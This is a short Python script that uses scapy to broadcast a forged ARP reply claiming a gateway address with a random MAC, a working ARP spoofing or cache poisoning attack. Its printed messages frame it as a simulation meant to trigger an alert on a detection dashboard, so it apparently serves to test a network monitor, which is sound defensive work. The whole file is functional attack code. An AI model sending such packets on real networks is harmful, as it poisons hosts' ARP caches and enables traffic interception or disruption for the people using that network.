from scapy.all import ARP, Ether, sendp, RandMAC

# UPDATED TARGETS
FAKE_GATEWAY_IP = "10.246.68.31" 
FAKE_MAC = str(RandMAC()) # Generates a unique hacker MAC

def run_attack():
    print(f"[*] Simulating attack on {FAKE_GATEWAY_IP}...")
    print(f"[*] Injected Malicious MAC: {FAKE_MAC}")

    # Create a malicious ARP Reply
    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
        op=2, 
        psrc=FAKE_GATEWAY_IP, 
        hwsrc=FAKE_MAC,
        pdst="255.255.255.255", 
        hwdst="ff:ff:ff:ff:ff:ff"
    )

    # Send the poison packet
    sendp(packet, verbose=False)
    print("[+] Packet sent. Check Dashboard for Alert.")

if __name__ == "__main__":
    run_attack()